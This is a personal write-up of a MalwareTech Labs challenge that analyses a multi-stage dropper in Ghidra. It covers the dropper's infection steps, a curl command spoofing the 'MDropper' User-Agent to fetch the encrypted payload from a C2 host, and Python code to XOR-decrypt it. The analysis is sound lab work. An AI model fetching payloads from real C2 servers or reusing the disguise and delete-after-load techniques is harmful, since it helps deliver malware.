---
title: "MalwareTech Labs: Multistage - Multi-stage Dropper Analysis"
summary: "Analyzed a dropper in Ghidra that fetches an encrypted second stage from C2, decrypts and integrity-checks it, then loads it as a DLL disguised as a photo; reproduced the decryption in Python"
type: personal
role: "Solo"
period: "2026.10"
tags: ["Malware Analysis", "Ghidra", "Dropper", "Python"]
cat: malware
order: 3
list_title: "MalwareTech Labs: Multistage dropper analysis"
kind: "malware"
finding: "Got past a User-Agent check found through static analysis, then rebuilt the DLL with a 32-byte XOR key carried in the response"
key_num: "6"
key_label: "infection steps"
---

| Item | Detail |
|---|---|
| Target | MalwareTech Labs Multistage challenge (64-bit Windows executable) |
| Static analysis | Ghidra (MacBook) |
| Reproduction | `curl`, Python decryption script |
| Result | Second-stage DLL recovered (MZ header confirmed) |

## Overview
The first executable does nothing malicious by itself: it is a **dropper that downloads and runs a second-stage payload**. I read the whole infection flow in Ghidra, found what the server requires and how the payload is decrypted, and reproduced the process.

## 1. Infection flow
From the main function (`FUN_140001c70`):

```text
1. Download data from https://malware.vip/3/get_payload   (FUN_140001860)
2. XOR-decrypt the data                                      (FUN_140001b50)
3. Verify integrity: SHA-256 vs a hardcoded 32-byte value    (FUN_140001f80)
4. Check that the first 2 bytes are 'MZ' (a PE file)
5. Save as %TEMP%\photo.jpg and load it with LoadLibraryA
6. Resolve GetFlag with GetProcAddress, run it, show the MD5 of the result in a message box
7. Delete photo.jpg (cleanup)
```

Two techniques stand out:

- **Extension disguise**: the file is named `photo.jpg`, but `LoadLibraryA` loads by PE structure, not extension, so it runs as a DLL while looking like a picture.
- **Delete after load**: the file is removed from disk once loaded.

## 2. Correcting a wrong guess about a function's role
I first assumed the hardcoded 32-byte array and `FUN_140001f80` were **a decryption key and a decryption function**. The function body, however, computes a hash with Windows CryptoAPI:

```c
CryptCreateHash(prov, 0x800c, ...);   // 0x800c = CALG_SHA_256
CryptHashData(hash, data, len, 0);    // SHA-256 of the downloaded data
CryptGetHashParam(hash, 2, out, ...); // get the 32-byte digest
FUN_140001ef0(expected, out, len);    // compare with the hardcoded value (memcmp)
```

So the array was **the expected hash of the payload**, and the function was an **integrity check**, not decryption. The real decryption was `FUN_140001b50`, called just before it:

```c
for (i = 0; i < len; i++)
    data[i] = data[i] ^ key[i % 0x20];   // XOR with a repeating 32-byte key
```

## 3. Server-side anti-analysis: User-Agent check
A plain request to the payload URL was rejected with `Unauthorized: invalid useragent`. The server only answers **requests that look like the real dropper**.

The download function (`FUN_140001860`) uses WinINet `InternetOpenA` with the hardcoded User-Agent **`MDropper`**. Requesting with the same value returned the data:

```bash
curl -A "MDropper" -sL https://malware.vip/3/get_payload -o payload.bin
```

## 4. Response layout and reproducing the decryption
`file` reported the download only as `data`, and its first bytes looked random, so it was still encrypted. Matching the decryption routine against the bytes showed **the key ships inside the response**:

| Offset | Size | Content |
|---|---|---|
| 0 | 4B | Payload length (little-endian, 17,408 here) |
| 4 | 32B | XOR key |
| 36 | length | Encrypted payload |

A Python script (`decrypt_payload.py`) decrypts it and writes a Markdown report:

```python
length = struct.unpack("<I", data[0:4])[0]
key = data[4:36]
ciphertext = data[36:36 + length]
decoded = bytes(c ^ key[i % 32] for i, c in enumerate(ciphertext))
```

```text
- Length field: 17408
- Extracted ciphertext length: 17408
- MZ header: True
- First 16 bytes (hex): 4d5a90000300000004000000ffff0000
```

The `4D 5A` (MZ) start and the typical DOS header pattern after it confirm the decryption.

## 5. Environment

- Static analysis and decryption were done **on the MacBook only**; the DLL is a Windows x64 PE and cannot run on Apple Silicon.
- Running the recovered DLL (calling `GetFlag`) was kept to the **isolated FLARE-VM**, after taking a snapshot.

## Limitations

- The recovered DLL's internals (what `GetFlag` does) are not analyzed on this page.
- I did not reproduce the SHA-256 integrity check (step 3); correctness was judged from the MZ and DOS header pattern.

## Takeaways

- **Judge a function by the APIs it calls, not by a guess**: the "32 bytes = key" assumption fell apart on a single `CALG_SHA_256` constant. A guess stays a hypothesis until the code confirms it.
- **Server-side conditions are part of the analysis**: a User-Agent string in the binary was the key to the C2. Network IOCs include request traits like User-Agent, not just IPs and URLs.
- **Common real-world pattern**: multi-stage download, extension disguise and delete-after-load are a frequent combination in real droppers.
